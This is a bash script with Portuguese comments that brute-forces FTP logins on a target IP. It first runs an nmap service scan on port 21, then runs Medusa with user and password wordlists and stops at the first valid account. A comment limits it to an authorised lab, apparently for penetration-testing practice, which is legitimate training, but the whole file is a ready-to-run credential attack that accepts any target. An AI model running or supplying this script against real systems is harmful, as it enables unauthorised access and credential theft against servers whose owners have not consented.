#!/usr/bin/env bash
#
# ftp_bruteforce.sh
# Ataque de força bruta em FTP com Medusa — uso exclusivo em laboratório autorizado.
#
# Uso: ./ftp_bruteforce.sh <IP_ALVO>

set -euo pipefail

TARGET="${1:?Informe o IP do alvo. Uso: $0 <IP_ALVO>}"
USERS="../wordlists/users.txt"
PASSWORDS="../wordlists/passwords.txt"

echo "[*] Reconhecimento inicial (Nmap)..."
nmap -sV -p21 "$TARGET"

echo "[*] Iniciando ataque de força bruta em FTP contra $TARGET ..."
medusa -h "$TARGET" \
       -U "$USERS" \
       -P "$PASSWORDS" \
       -M ftp \
       -t 4 \
       -f

echo "[*] Concluído. Verifique a saída acima por credenciais válidas (ACCOUNT FOUND)."
echo "[*] Para validar manualmente: ftp $TARGET"
